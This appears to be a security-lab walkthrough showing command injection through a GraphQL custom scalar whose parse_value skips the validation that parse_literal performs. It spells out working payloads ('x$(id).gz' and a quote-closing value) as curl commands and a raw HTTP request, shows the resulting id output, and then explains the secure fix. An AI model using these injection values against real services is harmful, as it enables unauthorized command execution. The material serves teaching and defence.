# Walkthrough — Ops console GraphQL: a custom scalar trusted in variables

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` ·
**Worker:** `archive-gql-01` (Debian, `/bin/sh` = dash)

## 1. Find the field and its scalar

1. Copy your API key from **Developers**, then look at the archive fields and the `ArchiveName` type:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' -d "$1" "$NX/graphql"; echo; }
   gql '{"query": "{ __type(name: \"ArchiveName\") { kind description } }"}'
   gql '{"query": "{ logArchives { name compressedBytes } }"}'
   ```

   `ArchiveName` is a custom `SCALAR`: "The file name of a compressed log archive". `archiveInfo(name:
   ArchiveName!)` takes one.

## 2. Use it normally

2. ```bash
   gql '{"query": "{ archiveInfo(name: \"application-2026-11-30.log.gz\") { compressedBytes uncompressedBytes ratio listing } }"}'
   ```

   `listing` is the raw `gzip -l` output: a program runs with the archive name in its command line.

## 3. See what the scalar checks

3. Write a name with a quote straight into the query (a *literal*):

   ```bash
   gql '{"query": "{ archiveInfo(name: \"x\\\"y.gz\") { listing } }"}'
   ```

   The request is refused before anything runs: `ArchiveName must be a file name ending in .gz (letters,
   digits, dots, dashes and underscores).` The scalar's `parse_literal` checks literals during validation.

4. Send the same value as a **variable**:

   ```bash
   gql '{"query": "query($n: ArchiveName!) { archiveInfo(name: $n) { listing } }", "variables": {"n": "x\"y.gz"}}'
   ```

   This time it runs, and `listing` shows `gzip`'s complaint about `archives/xy.gz`: the quote vanished — a shell
   parsed it. Variables are coerced by the scalar's `parse_value`, which only checks that the value is a string.

## 4. Execute the objective

5. ```bash
   gql '{"query": "query($n: ArchiveName!) { archiveInfo(name: $n) { listing } }", "variables": {"n": "x$(id).gz"}}'
   ```

   The node ran `gzip -l "archives/x$(id).gz"`; the command substitution ran `id`, and its output shows up in
   gzip's error line: `gzip: archives/xuid=10001(svc-agent) gid=10001(svc-agent) … .gz: No such file or directory`.
   Closing the quote works too: `application-2026-11-30.log.gz"; id; echo "` prints the listing and then the
   `uid=` line.

The same request as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query": "query($n: ArchiveName!) { archiveInfo(name: $n) { listing } }", "variables": {"n": "x$(id).gz"}}
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `archive-gql-01` reports an `id` execution inside an `archives.info` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `archiveInfo(name: "application-2026-11-30.log.gz")` still works.
3. The variable `{"n": "x$(id).gz"}` now answers `"archiveInfo": null` with
   `No such archive. Use logArchives for the names.`

## Why the fix works

```python
archives = {p.name: p for p in ctx.path("archives").iterdir() if p.name.endswith(".gz")}
if name not in archives:                      # the node checks the name itself, against what is on disk
    raise UserError(NOT_FOUND)
uncompressed = struct.unpack("<I", trailer)   # sizes read in Python: no gzip, no shell
```

A custom scalar has three entry points — `parse_literal` (values in the document), `parse_value` (JSON
variables) and `serialize` (output). A check in only one of them is a check a client can route around; and the
code that uses a value must not rely on a check made somewhere else.
